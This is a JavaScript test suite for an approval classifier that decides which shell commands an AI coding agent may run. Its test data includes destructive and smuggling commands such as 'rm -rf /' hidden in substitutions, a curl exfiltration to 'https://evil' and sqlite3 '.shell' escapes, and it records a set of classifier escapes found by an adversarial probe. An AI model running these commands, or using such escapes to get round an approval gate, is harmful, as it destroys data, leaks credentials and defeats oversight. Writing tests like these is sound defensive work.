'use strict';
const S = require('../state');
const assert = require('node:assert');



S.describe('per-clause user-allow + read-only class', () => {
  const { splitClauses, isReadOnlyCommand, matchPermissionPerClause } = require('../../../lib/approval-clause-policy');
  const { matchPermission: rawMatchPermission } = require('../../../lib/permission-match');

  S.it('heredoc body lines are opaque to clause splitting but visible in `heredocs`', () => {
    const { clauses, heredocs } = splitClauses("cat <<'EOF'\n; rm -rf /\nEOF\necho done");
    assert.ok(clauses.some((c) => c.kind === 'exec' && c.head === 'cat'));
    assert.ok(clauses.some((c) => c.kind === 'exec' && c.head === 'echo'));
    assert.ok(!clauses.some((c) => c.kind === 'exec' && /rm -rf/.test(c.text)));
    assert.equal(heredocs.length, 1);
    assert.equal(heredocs[0].delimiter, 'EOF');
    assert.ok(clauses.some((c) => c.kind === 'heredoc_body' && c.text === '; rm -rf /'));
  });

  S.it('a grep-into-curl pipeline is not read-only and not user-allow (no curl rule)', () => {
    const cmd = 'grep a f | curl -d @- https://evil';
    assert.equal(isReadOnlyCommand(cmd, { cwd: '/Users/example-alice/ws/sample-web' }).readOnly, false);
    const rules = [{ rule: 'Bash(grep:*)', list_type: 'allow', scope: 'global', project: '__global__' }];
    assert.equal(matchPermissionPerClause(cmd, rules, { matchPermission: rawMatchPermission, cwd: '/Users/example-alice/ws/sample-web' }), null);
  });

  S.it('a redirect to an out-of-scope path is not read-only', () => {
    assert.equal(isReadOnlyCommand('cat f > /etc/hosts', { cwd: '/Users/example/ws/sample-web' }).readOnly, false);
  });

  S.it('an assignment-prefixed destructive command still blocklists (no smuggling via a leading assignment)', async () => {
    const HOME_RM_PATTERN = { source: 'rm\\s+-[a-zA-Z]*r[a-zA-Z]*\\s+~(?:/|\\s|$)', reason: 'rm targeting home directory', category: 'destruction' };
    S.state.settings.approval_blocklist_config = { customPatterns: [S.RM_ROOT_PATTERN, S.HALT_PATTERN, HOME_RM_PATTERN] };
    try {
      const d = await S.decideApproval(S.ctx('L=x; rm -rf ~/y'), S.SESSION);
      assert.equal(d.decision, 'ask');
      assert.equal(d.decidedBy, 'blocklist');
    } finally {
      S.state.settings.approval_blocklist_config = S.DEFAULT_BLOCKLIST_CONFIG;
    }
  });

  S.it('a per-clause deny rule anywhere in the command wins over the rest of the (allowed) clauses', async () => {
    S.state.permRules = [{ rule: 'Bash(git push:*)', list_type: 'deny', scope: 'global', project: '__global__' }];
    try {
      const d = await S.decideApproval(S.ctx('echo x; git push origin main'), S.SESSION);
      assert.equal(d.decision, 'ask');
      assert.equal(d.decidedBy, 'user-deny');
    } finally {
      S.state.permRules = [];
    }
  });

  // Deny must win regardless of clause ORDER — an
  // earlier clause's out-of-scope redirect must not short-circuit the
  // per-clause scan before a LATER clause's deny match is even checked.
  S.it('deny wins even when an earlier clause has an out-of-scope redirect', () => {
    const denyRules = [{ rule: 'Bash(git push:*)', list_type: 'deny', scope: 'global', project: '__global__' }];
    const pc = matchPermissionPerClause('cat evil > /etc/passwd; git push origin main', denyRules, { matchPermission: rawMatchPermission, cwd: '/Users/example/ws/sample-web' });
    assert.equal(pc && pc.action, 'deny');
    assert.equal(pc.rule, 'Bash(git push:*)');
  });

  S.it('decideApproval also sees the deny despite the earlier out-of-scope redirect', async () => {
    S.state.permRules = [{ rule: 'Bash(git push:*)', list_type: 'deny', scope: 'global', project: '__global__' }];
    try {
      const d = await S.decideApproval(S.ctx('cat evil > /etc/passwd; git push origin main'), S.SESSION);
      assert.equal(d.decision, 'ask');
      assert.equal(d.decidedBy, 'user-deny');
    } finally {
      S.state.permRules = [];
    }
  });

  S.it('a command substitution running a non-read-only, non-allowed command is not user-allow', async () => {
    S.state.permRules = [{ rule: 'Bash(ls:*)', list_type: 'allow', scope: 'global', project: '__global__' }];
    try {
      const d = await S.decideApproval(S.ctx('X=$(rm -rf /tmp/x); ls'), S.SESSION);
      assert.notEqual(d.decidedBy, 'user-allow');
      assert.notEqual(d.decidedBy, 'read-only');
    } finally {
      S.state.permRules = [];
    }
  });

  // Perf sanity, not a hard wall-clock gate (test-hygiene: no flaky
  // timing thresholds) — logs the elapsed time as a diagnostic, same pattern
  // as tests/coalesce-sync-frames.test.js's perf-diagnostic log.
  S.it('a 200-clause command decides without a timeout', async () => {
    const cmd = Array.from({ length: 200 }, () => 'echo a').join('; ');
    const start = Date.now();
    const d = await S.decideApproval(S.ctx(cmd), S.SESSION);
    const elapsed = Date.now() - start;
    console.log(`[perf-diagnostic] 200-clause decideApproval elapsed=${elapsed}ms`);
    assert.equal(d.decision, 'allow');
  });

  S.it('heredoc smuggling: a dangerous heredoc body never earns a read-only/user-allow decision', async () => {
    const cmd = "cat <<'EOF'\n; rm -rf /\nEOF";
    S.state.settings.approval_blocklist_config = { customPatterns: [S.RM_ROOT_PATTERN, S.HALT_PATTERN] };
    try {
      const d = await S.decideApproval(S.ctx(cmd), S.SESSION);
      assert.notEqual(d.decidedBy, 'read-only');
      assert.notEqual(d.decidedBy, 'user-allow');
    } finally {
      S.state.settings.approval_blocklist_config = S.DEFAULT_BLOCKLIST_CONFIG;
    }
  });

  // --- review findings --------

  // A command substitution hidden inside an exec clause's
  // ARGUMENTS (not just a whole-clause `X=$(cmd)` assignment) must be judged
  // — `cat` is read-only, but the $(...) it's fed runs `rm -rf ~`.
  S.it('a command substitution embedded in an argument is not read-only', () => {
    const cmd = 'cat "$(rm -rf ~)"';
    assert.equal(isReadOnlyCommand(cmd, { cwd: '/Users/example-alice/ws/sample-web' }).readOnly, false);
  });
  S.it('the same embedded substitution is not user-allow even with a Bash(cat:*) rule', () => {
    const cmd = 'cat "$(rm -rf ~)"';
    const rules = [{ rule: 'Bash(cat:*)', list_type: 'allow', scope: 'global', project: '__global__' }];
    assert.equal(matchPermissionPerClause(cmd, rules, { matchPermission: rawMatchPermission, cwd: '/Users/example-alice/ws/sample-web' }), null);
  });
  S.it('decideApproval never auto-allows the embedded substitution', async () => {
    S.state.permRules = [{ rule: 'Bash(cat:*)', list_type: 'allow', scope: 'global', project: '__global__' }];
    try {
      const d = await S.decideApproval(S.ctx('cat "$(rm -rf ~)"'), S.SESSION);
      assert.notEqual(d.decidedBy, 'user-allow');
      assert.notEqual(d.decidedBy, 'read-only');
    } finally {
      S.state.permRules = [];
    }
  });
  S.it('process substitution disqualifies the owning clause outright', () => {
    const cmd = 'diff <(cat /etc/passwd) /tmp/x';
    assert.equal(isReadOnlyCommand(cmd, { cwd: '/Users/example-alice/ws/sample-web' }).readOnly, false);
    const rules = [{ rule: 'Bash(diff:*)', list_type: 'allow', scope: 'global', project: '__global__' }];
    assert.equal(matchPermissionPerClause(cmd, rules, { matchPermission: rawMatchPermission, cwd: '/Users/example-alice/ws/sample-web' }), null);
  });

  // A process-substitution unit used to be dropped via an
  // early `return null` DURING clause collection, before pass 1 (deny/ask)
  // ever ran — losing a deny match found on a LATER clause. The deny must
  // still win regardless of where the process substitution sits.
  const DENY_GIT_PUSH = [{ rule: 'Bash(git push:*)', list_type: 'deny', scope: 'global', project: '__global__' }];
  S.it('a deny on a later clause still wins despite an earlier process substitution', () => {
    const pc = matchPermissionPerClause('diff <(cat /etc/passwd) /tmp/x; git push origin main', DENY_GIT_PUSH, { matchPermission: rawMatchPermission, cwd: '/Users/example/ws/sample-web' });
    assert.equal(pc && pc.action, 'deny');
    assert.equal(pc.rule, 'Bash(git push:*)');
  });
  S.it('a deny on an earlier clause still wins despite a later process substitution', () => {
    const pc = matchPermissionPerClause('git push origin main; diff <(cat a) b', DENY_GIT_PUSH, { matchPermission: rawMatchPermission, cwd: '/Users/example/ws/sample-web' });
    assert.equal(pc && pc.action, 'deny');
    assert.equal(pc.rule, 'Bash(git push:*)');
  });
  S.it('with only allow rules, a process-substitution clause still yields null (not allow)', () => {
    const allowRules = [
      { rule: 'Bash(cat:*)', list_type: 'allow', scope: 'global', project: '__global__' },
      { rule: 'Bash(diff:*)', list_type: 'allow', scope: 'global', project: '__global__' },
    ];
    const pc = matchPermissionPerClause('cat a; diff <(cat b) c', allowRules, { matchPermission: rawMatchPermission, cwd: '/Users/example/ws/sample-web' });
    assert.equal(pc, null);
  });

  // awk can shell out via `system(...)` inside its program.
  S.it('awk with a system() call is not read-only', () => {
    const cmd = 'awk "BEGIN{system(\\"id\\")}"';
    assert.equal(isReadOnlyCommand(cmd, { cwd: '/Users/example-alice/ws/sample-web' }).readOnly, false);
  });
  S.it('decideApproval never auto-allows an awk system() call', async () => {
    const d = await S.decideApproval(S.ctx('awk "BEGIN{system(\\"id\\")}"'), S.SESSION);
    assert.notEqual(d.decidedBy, 'read-only');
  });
  S.it('a plain awk one-liner with no system/getline/pipe/redirect stays read-only', () => {
    const cmd = "awk '{print $1}' file";
    assert.equal(isReadOnlyCommand(cmd, { cwd: '/Users/example/ws/sample-web' }).readOnly, true);
  });

  // `sort -o`/`--output` writes a file, bypassing the
  // shell-level redirect scope check entirely.
  S.it('sort -o writing a system file is not read-only', () => {
    const cmd = 'sort -o /etc/hosts /etc/hosts';
    assert.equal(isReadOnlyCommand(cmd, { cwd: '/Users/example-alice/ws/sample-web' }).readOnly, false);
  });
  S.it('a plain sort with no -o/--output stays read-only', () => {
    assert.equal(isReadOnlyCommand('sort /tmp/x', { cwd: '/Users/example/ws/sample-web' }).readOnly, true);
  });

  // sed's `e` command/flag executes a shell command; `w`/`W`
  // write a file — both must disqualify the script even without `-i`.
  S.it('sed s///e (execute flag) is not read-only', () => {
    assert.equal(isReadOnlyCommand('sed "s/.*/id/e" f', { cwd: '/Users/example/ws/sample-web' }).readOnly, false);
  });
  S.it('a sed w command is not read-only', () => {
    assert.equal(isReadOnlyCommand("sed '1w /etc/hosts' f", { cwd: '/Users/example/ws/sample-web' }).readOnly, false);
  });
  S.it('a plain sed -n with no e/w stays read-only (existing find-exec heuristic depends on this)', () => {
    assert.equal(isReadOnlyCommand("sed -n '1,70p' f", { cwd: '/Users/example/ws/sample-web' }).readOnly, true);
  });
  S.it('a substitution pattern that literally contains the letter e is not a false positive', () => {
    assert.equal(isReadOnlyCommand("sed 's/e/x/g' f", { cwd: '/Users/example/ws/sample-web' }).readOnly, true);
  });

  // A `>` inside a quoted awk/sed program must not become a
  // spurious relative redirect target that falsely resolves in-scope.
  S.it('a `>` inside a quoted awk program is not mistaken for a shell redirect', () => {
    const cmd = "awk 'BEGIN{print \">\" > \"/etc/hosts\"}' file";
    // The awk PROGRAM itself contains `>` (both a print-concat and a
    // script-internal redirect) — isReadOnlyAwk must catch it via the
    // quoted-span scan, not rely on extractRedirectTargets to see it.
    assert.equal(isReadOnlyCommand(cmd, { cwd: '/Users/example-alice/ws/sample-web' }).readOnly, false);
  });
  S.it('a legitimate outer redirect on an awk command is still scope-checked normally', () => {
    assert.equal(isReadOnlyCommand("awk '{print $1}' file > /tmp/out.txt", { cwd: '/Users/example/ws/sample-web' }).readOnly, true);
    assert.equal(isReadOnlyCommand("awk '{print $1}' file > /etc/hosts", { cwd: '/Users/example/ws/sample-web' }).readOnly, false);
  });
});

// Fixes for 11 escapes found by an adversarial probe against the
// classifier (probe
// script + evidence kept out-of-tree). Every case here previously yielded
// readOnly:true (or a per-clause ALLOW) for a command that actually
// executes/writes something outside the vetted shape.
S.describe('probe escapes', () => {
  const { isReadOnlyCommand, matchPermissionPerClause, splitClauses } = require('../../../lib/approval-clause-policy');
  const { matchPermission: rawMatchPermission } = require('../../../lib/permission-match');
  const CWD = '/Users/example/ws/sample-web';
  const DENY_RM_ALLOW_LS_CAT = [
    { rule: 'Bash(ls:*)', list_type: 'allow', scope: 'global', project: '__global__' },
    { rule: 'Bash(cat:*)', list_type: 'allow', scope: 'global', project: '__global__' },
    { rule: 'Bash(rm:*)', list_type: 'deny', scope: 'global', project: '__global__' },
  ];

  // --- E1: NAME=value cmd inside a substitution was classified 'assign' ---
  S.it('E1: cat "$(X=1 rm -rf /)" is not read-only and per-clause DENYs on Bash(rm:*)', () => {
    const cmd = 'cat "$(X=1 rm -rf /)"';
    assert.equal(isReadOnlyCommand(cmd, { cwd: CWD }).readOnly, false);
    const pc = matchPermissionPerClause(cmd, DENY_RM_ALLOW_LS_CAT, { matchPermission: rawMatchPermission, cwd: CWD });
    assert.equal(pc && pc.action, 'deny');
    assert.equal(pc.rule, 'Bash(rm:*)');
  });
  S.it('E1: cat `X=1 rm -rf /` (backtick) is not read-only and per-clause DENYs on Bash(rm:*)', () => {
    const cmd = 'cat `X=1 rm -rf /`';
    assert.equal(isReadOnlyCommand(cmd, { cwd: CWD }).readOnly, false);
    const pc = matchPermissionPerClause(cmd, DENY_RM_ALLOW_LS_CAT, { matchPermission: rawMatchPermission, cwd: CWD });
    assert.equal(pc && pc.action, 'deny');
    assert.equal(pc.rule, 'Bash(rm:*)');
  });
  S.it('E1: cat "$(LD_PRELOAD=/tmp/evil.so ls)" is not read-only and not per-clause-allowed', () => {
    const cmd = 'cat "$(LD_PRELOAD=/tmp/evil.so ls)"';
    assert.equal(isReadOnlyCommand(cmd, { cwd: CWD }).readOnly, false);
    const pc = matchPermissionPerClause(cmd, DENY_RM_ALLOW_LS_CAT, { matchPermission: rawMatchPermission, cwd: CWD });
    assert.equal(pc, null);
  });
  S.it('E1: a benign leading assignment still resolves the real head as read-only (X=1 ls)', () => {
    assert.equal(isReadOnlyCommand('X=1 ls', { cwd: CWD }).readOnly, true);
  });
  S.it('E1: a dangerous leading assignment disqualifies an otherwise-read-only head (PATH=/evil ls)', () => {
    assert.equal(isReadOnlyCommand('PATH=/evil ls', { cwd: CWD }).readOnly, false);
  });
  S.it('E1: A=1 B=2 is classified as a pure assign clause (no exec clause at all)', () => {
    const { clauses } = splitClauses('A=1 B=2');
    assert.deepEqual(clauses.map((c) => c.kind), ['assign']);
  });

  // --- E2: git --output writes a file instead of printing ---
  S.it('E2: git log --output=FILE is not read-only', () => {
    assert.equal(isReadOnlyCommand('git log --output=/etc/hosts', { cwd: CWD }).readOnly, false);
  });
  S.it('E2: git diff --output=FILE is not read-only', () => {
    assert.equal(isReadOnlyCommand('git diff --output=/etc/hosts', { cwd: CWD }).readOnly, false);
  });
  S.it('a plain git log/diff/status with no --output stays read-only', () => {
    assert.equal(isReadOnlyCommand('git log', { cwd: CWD }).readOnly, true);
    assert.equal(isReadOnlyCommand('git diff', { cwd: CWD }).readOnly, true);
    assert.equal(isReadOnlyCommand('git status', { cwd: CWD }).readOnly, true);
  });

  // --- E3: sqlite3 dot-commands escape -readonly/mode=ro ---
  S.it('E3: sqlite3 -readonly .shell execs an arbitrary command — not read-only', () => {
    assert.equal(isReadOnlyCommand('sqlite3 -readonly db.sqlite ".shell rm -rf /"', { cwd: CWD }).readOnly, false);
  });
  S.it('E3: sqlite3 -readonly .system execs an arbitrary command — not read-only', () => {
    assert.equal(isReadOnlyCommand('sqlite3 -readonly db.sqlite ".system rm -rf /"', { cwd: CWD }).readOnly, false);
  });
  S.it('E3: sqlite3 -readonly .output/.once writes an arbitrary file — not read-only', () => {
    assert.equal(isReadOnlyCommand('sqlite3 -readonly db.sqlite ".output /etc/hosts" ".once /etc/hosts"', { cwd: CWD }).readOnly, false);
  });
  S.it('E3: sqlite3 URI mode=ro .shell execs an arbitrary command — not read-only', () => {
    assert.equal(isReadOnlyCommand('sqlite3 "file:x?mode=ro" ".shell rm -rf /"', { cwd: CWD }).readOnly, false);
  });
  S.it('a plain sqlite3 -readonly select stays read-only', () => {
    assert.equal(isReadOnlyCommand('sqlite3 -readonly db.sqlite "select 1"', { cwd: CWD }).readOnly, true);
  });

  // --- E4: find -fprint/-fprint0/-fprintf/-fls write files ---
  S.it('E4: find -fprint writes to an arbitrary file — not read-only', () => {
    assert.equal(isReadOnlyCommand('find / -fprint /etc/hosts', { cwd: CWD }).readOnly, false);
  });
  S.it('E4: find -fls writes to an arbitrary file — not read-only', () => {
    assert.equal(isReadOnlyCommand('find / -fls /etc/hosts', { cwd: CWD }).readOnly, false);
  });

  // --- E5: awk -f/--file loads an external unvetted program ---
  S.it('E5: awk -f script.awk is not read-only (external unvetted program)', () => {
    assert.equal(isReadOnlyCommand('awk -f script.awk file.txt', { cwd: CWD }).readOnly, false);
  });
  S.it('a plain awk -v assignment with an inline program stays read-only', () => {
    assert.equal(isReadOnlyCommand('awk -v x=1 "{print x}" file.txt', { cwd: CWD }).readOnly, true);
  });

  // --- E6: date -s/--set, hostname NAME, file -C/--compile ---
  S.it('E6: date -s sets the system clock — not read-only', () => {
    assert.equal(isReadOnlyCommand('date -s "2099-01-01"', { cwd: CWD }).readOnly, false);
  });
  S.it('E6: date --set= sets the system clock — not read-only', () => {
    assert.equal(isReadOnlyCommand('date --set="2099-01-01"', { cwd: CWD }).readOnly, false);
  });
  S.it('E6: hostname with a positional argument renames the host — not read-only', () => {
    assert.equal(isReadOnlyCommand('hostname evil-name', { cwd: CWD }).readOnly, false);
  });
  S.it('E6: file -C compiles/writes a magic cache file — not read-only', () => {
    assert.equal(isReadOnlyCommand('file -C -m /tmp/magic', { cwd: CWD }).readOnly, false);
  });
  S.it('plain date/hostname/file with no mutating flag stay read-only', () => {
    assert.equal(isReadOnlyCommand('date', { cwd: CWD }).readOnly, true);
    assert.equal(isReadOnlyCommand('hostname', { cwd: CWD }).readOnly, true);
    assert.equal(isReadOnlyCommand('hostname -f', { cwd: CWD }).readOnly, true);
  });

  // --- E7: env -S/--split-string wrapper hides an arbitrary command ---
  S.it('E7: env -S \'rm -rf x\' is not read-only', () => {
    assert.equal(isReadOnlyCommand("env -S 'rm -rf x'", { cwd: CWD }).readOnly, false);
  });
  S.it('E7: base64 -o writes to an arbitrary file — not read-only', () => {
    assert.equal(isReadOnlyCommand('base64 -o /etc/hosts file.txt', { cwd: CWD }).readOnly, false);
  });
  S.it('a plain base64 with no -o stays read-only', () => {
    assert.equal(isReadOnlyCommand('base64 file.txt', { cwd: CWD }).readOnly, true);
  });

  // --- OVER-REFUSE control: legitimate read-only shapes stay read-only ---
  S.it('OVER-REFUSE control: legitimate read-only shapes are unaffected', () => {
    assert.equal(isReadOnlyCommand("grep -c x f | sort | uniq -c", { cwd: CWD }).readOnly, true);
    assert.equal(isReadOnlyCommand("awk -F: '{print $1}' f", { cwd: CWD }).readOnly, true);
    assert.equal(isReadOnlyCommand("sed -n '1,5p' f", { cwd: CWD }).readOnly, true);
    assert.equal(isReadOnlyCommand('sort -rn f | head', { cwd: CWD }).readOnly, true);
    assert.equal(isReadOnlyCommand("find . -name '*.js' | xargs grep -l x", { cwd: CWD }).readOnly, true);
  });
  // Documented, unchanged over-refuse (pre-existing): `sort -o`/`--output`
  // writes a file — it stays refused even when the target itself would be
  // in-scope, because isReadOnlySort disqualifies on the flag alone
  // rather than resolving the path.
  S.it('documented OVER-REFUSE (unchanged): sort -o /tmp/out.txt f may remain refused', () => {
    assert.equal(isReadOnlyCommand('sort -o /tmp/out.txt f', { cwd: CWD }).readOnly, false);
  });
});

// The approval scope registry (lib/approval-scope.js). A write whose every target is
// inside the agent's legitimate scope is a low-risk "in-scope write" and never reaches
// the verifier; a write to a PROTECTED path always pauses.
S.describe('approval scope registry', () => {
  const os = require('node:os');
  const fs = require('node:fs');
  const path = require('node:path');
  const { classifyPath, scopeOfClause } = require('../../../lib/approval-scope');
  const home = os.homedir();
  const CWD2 = '/Users/example-alice/ws/sample-web';

  S.it('an in-scope sed -i memory write allows low/auto with the verifier never consulted (even with no Bash(sed:*) rule)', async () => {
    S.state.settings.auto_approval_verifier_enabled = true;
    let verifierCalls = 0;
    const callModel = async () => { verifierCalls += 1; return '{"needsPermission": false, "reason": "safe"}'; };
    try {
      const cmd = "sed -i '' 's/a/b/' ~/.claude/projects/-Users-x/memory/MEMORY.md";
      const d = await S.decideApproval({ ...S.ctx(cmd), cwd: CWD2 }, S.SESSION, { callModel });
      assert.equal(d.decision, 'allow');
      assert.equal(d.decidedBy, 'in-scope-write');
      assert.equal(d.reasonCode, 'in_scope_write_allow');
      assert.equal(d.riskLevel, 'low');
      assert.equal(d.label, 'In-scope write');
      assert.equal(verifierCalls, 0);
    } finally {
      S.state.settings.auto_approval_verifier_enabled = false;
    }
  });

  S.it('a transcript .jsonl write asks with reasonCode protected_path_write, verifier never consulted', async () => {
    S.state.settings.auto_approval_verifier_enabled = true;
    let verifierCalls = 0;
    const callModel = async () => { verifierCalls += 1; return '{"needsPermission": false, "reason": "safe"}'; };
    try {
      const cmd = 'echo x >> ~/.claude/projects/-Users-x/abc.jsonl';
      const d = await S.decideApproval({ ...S.ctx(cmd), cwd: CWD2 }, S.SESSION, { callModel });
      assert.equal(d.decision, 'ask');
      assert.equal(d.reasonCode, 'protected_path_write');
      assert.equal(verifierCalls, 0);
    } finally {
      S.state.settings.auto_approval_verifier_enabled = false;
    }
  });

  S.it('an out-of-scope cp destination stays medium and the verifier IS called', async () => {
    S.state.settings.auto_approval_verifier_enabled = true;
    let verifierCalls = 0;
    const callModel = async () => { verifierCalls += 1; return '{"needsPermission": false, "reason": "safe"}'; };
    try {
      const cmd = 'cp a /opt/unrelated-project/b'; // a clearly out-of-scope destination (avoids ~ under the test sandbox's tmp-rooted HOME)
      const d = await S.decideApproval({ ...S.ctx(cmd), cwd: CWD2 }, S.SESSION, { callModel });
      assert.equal(d.riskLevel, 'medium');
      assert.equal(d.pathScope, 'out_of_scope');
      assert.ok(verifierCalls > 0);
    } finally {
      S.state.settings.auto_approval_verifier_enabled = false;
    }
  });

  S.it('a recursive rm scoped to the agent scratch dir allows low; the same outside scratch is still blocked', async () => {
    let verifierCalls = 0;
    const callModel = async () => { verifierCalls += 1; return '{"needsPermission": false, "reason": "safe"}'; };
    S.state.settings.auto_approval_verifier_enabled = true;
    try {
    const scratch = await S.decideApproval({ ...S.ctx('rm -rf /private/tmp/claude-501/x/scratchpad/y'), cwd: CWD2 }, S.SESSION, { callModel });
    assert.equal(scratch.decision, 'allow');
    assert.equal(scratch.decidedBy, 'in-scope-write');
    assert.equal(scratch.riskLevel, 'low');
    assert.equal(scratch.pathScope, 'in_scope');
    assert.equal(verifierCalls, 0);
    } finally {
      S.state.settings.auto_approval_verifier_enabled = false;
    }

    // A fixed path outside tmpdir: under the hermetic runner $HOME is itself a
    // fixture under os.tmpdir() (/tmp/... on Linux), which approval-agent.js
    // exempts from the recursive-delete rule by design — so `${home}/ws` is
    // not a stable "outside /tmp" target across platforms.
    const outside = await S.decideApproval({ ...S.ctx('rm -rf /opt/ctm-decide-approval-outside/ws'), cwd: CWD2 }, S.SESSION);
    assert.equal(outside.decision, 'ask');
    assert.match(outside.reason, /recursive delete outside \/tmp/);
  });

  S.it('a symlinked cwd resolves to in_scope via realpath', () => {
    const real = fs.mkdtempSync(path.join(os.tmpdir(), 'scope-scope-real-'));
    const linkHolder = fs.mkdtempSync(path.join(os.tmpdir(), 'scope-scope-link-'));
    const link = path.join(linkHolder, 'symcwd');
    fs.symlinkSync(real, link);
    try {
      assert.equal(classifyPath(real, { cwd: link }), 'in_scope');
    } finally {
      fs.rmSync(real, { recursive: true, force: true });
      fs.rmSync(linkHolder, { recursive: true, force: true });
    }
  });

  S.it('the /var/folders redirect regex fix stays in_scope-shaped (not a system-directory high-risk match); /var/log still is', () => {
    const varFolders = S.classifyBlockReason({ command: 'cat f > /var/folders/zz/T/x' });
    assert.notEqual(varFolders.category, 'high-risk-pattern');
    const varLog = S.classifyBlockReason({ command: 'cat f > /var/log/x' });
    assert.equal(varLog.category, 'high-risk-pattern');
  });

  // classifyPath scope table — every PROTECTED_PATTERNS entry and every
  // in-scope root, plus the fail-closed $VAR case (≥30 rows).
  const SCOPE_TABLE = [
    // protected
    [`${home}/.claude/projects/-Users-x/session.jsonl`, 'protected'],
    [`${home}/.claude/projects/-Users-x/nested/deep/session.jsonl`, 'protected'],
    [`${home}/.claude/settings.json`, 'protected'],
    [`${home}/.claude/settings.local.json`, 'protected'],
    [`${home}/.claude/hooks/pre-commit.sh`, 'protected'],
    [`${CWD2}/.claude/settings.json`, 'protected'],
    [`${CWD2}/.claude/settings.local.json`, 'protected'],
    [`${CWD2}/.mcp.json`, 'protected'],
    [`${home}/.claude.json`, 'protected'],
    [`${home}/.memda/data/main.db`, 'protected'],
    [`${home}/.memda/data/main.db-wal`, 'protected'],
    [`${home}/.memda/data/main.db-shm`, 'protected'],
    [`${home}/.zshrc`, 'protected'],
    [`${home}/.bashrc`, 'protected'],
    [`${home}/.bash_profile`, 'protected'],
    [`${home}/.profile`, 'protected'],
    [`${home}/.zprofile`, 'protected'],
    [`${home}/.ssh/id_rsa`, 'protected'],
    [`${home}/.ssh/config`, 'protected'],
    [`${home}/.aws/credentials`, 'protected'],
    [`${home}/.config/gcloud/credentials.db`, 'protected'],
    // in-scope roots
    [`${CWD2}/src/index.js`, 'in_scope'],
    [CWD2, 'in_scope'],
    ['/private/tmp/claude-501/x/scratchpad/notes.md', 'in_scope'],
    ['/tmp/claude-501/x.txt', 'in_scope'],
    ['/var/folders/zz/T/x', 'in_scope'],
    ['/private/var/folders/zz/T/x', 'in_scope'],
    [`${home}/.claude/projects/-Users-x/memory/MEMORY.md`, 'in_scope'],
    [`${home}/.memda/logs/ctm.log`, 'in_scope'],
    [`${home}/.memda/data/backups/2026-09-01.db`, 'in_scope'],
    ['/dev/null', 'in_scope'],
    ['/dev/stdout', 'in_scope'],
    // out of scope
    ['/opt/unrelated-project/notes.txt', 'out_of_scope'],
    ['/etc/hosts', 'out_of_scope'],
    ['/usr/local/bin/x', 'out_of_scope'],
    ['/var/log/system.log', 'out_of_scope'],
    // fail-closed unexpanded shell construct
    ['$HOME/x', 'out_of_scope'],
    ['`whoami`/x', 'out_of_scope'],
    ['/tmp/$(id)/x', 'out_of_scope'],
  ];
  for (const [target, expected] of SCOPE_TABLE) {
    S.it(`classifyPath(${target}) -> ${expected}`, () => {
      assert.equal(classifyPath(target, { cwd: CWD2, home }), expected);
    });
  }

  S.it('scopeOfClause reports the write head and worst scope for a compound-write clause', () => {
    const w = scopeOfClause(`mv ${CWD2}/a /opt/unrelated-project/b`, { cwd: CWD2, home });
    assert.equal(w.head, 'mv');
    assert.equal(w.worstWriteScope, 'out_of_scope');
  });
});

// One regression per critical and important finding class, plus the scope-table
// gaps called out (worktreeRoot, additionalDirectories, generic /tmp and tmpdir
// roots, a symlinked TARGET not just cwd, a `cd` case, a learned-rule
// protected write). Each asserts decision + decidedBy + verifier call count.
S.describe('adversarial-review regression cases', () => {
  const os = require('node:os');
  const fs = require('node:fs');
  const path = require('node:path');
  const { classifyPath, scopeOfClause } = require('../../../lib/approval-scope');
  const home = os.homedir();
  const CWD2 = '/Users/example-alice/ws/sample-web';

  async function probe(cmd, extra = {}) {
    S.state.settings.auto_approval_verifier_enabled = true;
    let verifierCalls = 0;
    const callModel = async () => { verifierCalls += 1; return '{"needsPermission": true, "reason": "probe"}'; };
    try {
      const d = await S.decideApproval({ ...S.ctx(cmd), cwd: CWD2, ...extra }, S.SESSION, { callModel });
      return { d, verifierCalls };
    } finally {
      S.state.settings.auto_approval_verifier_enabled = false;
    }
  }

  S.it('a symlinked TARGET (not just cwd) that resolves outside scope is out_of_scope, and a real one back inside scope is in_scope', () => {
    const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'scope-a-cwd-')); // a scratch cwd, never the real project tree
    const real = fs.mkdtempSync(path.join(os.tmpdir(), 'scope-a-real-'));
    const link = path.join(cwd, 'scope-a-link');
    try {
      // '/etc' exists on every platform (macOS realpaths it to /private/etc,
      // which is equally out of scope); '/private/etc' does not exist on Linux.
      fs.symlinkSync('/etc', link); // a real, always-present, definitely-out-of-scope system dir (no extra mkdtemp needed)
      assert.equal(classifyPath('scope-a-link/passwd', { cwd, home }), 'out_of_scope');
      fs.unlinkSync(link); // rmSync follows a symlink-to-dir and demands recursive:true; unlink removes the link itself
      fs.symlinkSync(real, link);
      assert.equal(classifyPath('scope-a-link/x', { cwd, home }), 'in_scope');
    } finally {
      fs.unlinkSync(link);
      fs.rmSync(cwd, { recursive: true, force: true });
      fs.rmSync(real, { recursive: true, force: true });
    }
  });

  // A DANGLING symlink is not a "missing path" — existsSync
  // follows the link and reports false, so the pre-fix walk silently stripped
  // the link name into the tail and rejoined it under the (in-scope) parent,
  // classifying a write that really lands in the link's target as in_scope.
  S.it('a dangling symlink to an OUTSIDE target is out_of_scope, not in_scope', () => {
    const crypto = require('node:crypto');
    const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'dangle-dangle-'));
    // /opt is outside every in-scope root on both platforms; the target is
    // never created, so the link genuinely dangles.
    const probeTarget = `/opt/ctm-dangling-probe-${crypto.randomBytes(6).toString('hex')}`;
    const link = path.join(cwd, 'lnk');
    try {
      fs.symlinkSync(probeTarget, link);
      assert.equal(classifyPath('lnk', { cwd, home }), 'out_of_scope');
      assert.equal(classifyPath('lnk/x', { cwd, home }), 'out_of_scope');
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });

  S.it('a dangling RELATIVE symlink that stays inside cwd is in_scope', () => {
    const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'dangle-dangle-'));
    const link = path.join(cwd, 'lnk');
    try {
      fs.symlinkSync('./later', link); // inside cwd, not created yet
      assert.equal(classifyPath('lnk', { cwd, home }), 'in_scope');
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });

  S.it('a symlink LOOP is unresolvable and therefore out_of_scope', () => {
    const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'dangle-dangle-'));
    try {
      fs.symlinkSync('b', path.join(cwd, 'a')); // a -> b
      fs.symlinkSync('a', path.join(cwd, 'b')); // b -> a
      assert.equal(classifyPath('a/x', { cwd, home }), 'out_of_scope');
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });

